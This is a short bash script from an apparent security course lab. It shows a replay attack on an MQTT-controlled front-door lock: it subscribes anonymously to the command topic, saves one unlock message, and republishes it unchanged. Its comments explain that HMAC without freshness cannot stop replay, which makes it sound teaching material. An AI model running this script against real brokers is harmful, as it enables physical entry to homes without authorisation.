#!/usr/bin/env bash
# TP4 Part B - replay attack, run INSIDE the attacker container.
#   bash /attacker/partB.sh capture   # grab one unlock command off the broker
#   bash /attacker/partB.sh replay    # resend the captured command verbatim
#
# The attacker only needs to connect to the broker (anonymous) and subscribe --
# it never learns the pre-shared key. That is enough to REPLAY, which is exactly
# why authenticity (HMAC) alone is not sufficient without freshness.
set -u
MODE="${1:-capture}"
BROKER="${BROKER_IP:-172.30.0.10}"
TOPIC="${CMD_TOPIC:-home/frontdoor/command}"
CAP="/captures/captured_cmd.json"

case "$MODE" in
  capture)
    echo "[replay] subscribing to $TOPIC, waiting for one command..."
    mosquitto_sub -h "$BROKER" -t "$TOPIC" -C 1 > "$CAP"
    echo "[replay] CAPTURED: $(cat "$CAP")"
    ;;
  replay)
    echo "[replay] RESENDING captured command: $(cat "$CAP")"
    mosquitto_pub -h "$BROKER" -t "$TOPIC" -f "$CAP"
    echo "[replay] sent."
    ;;
  *) echo "usage: partB.sh capture|replay"; exit 1 ;;
esac
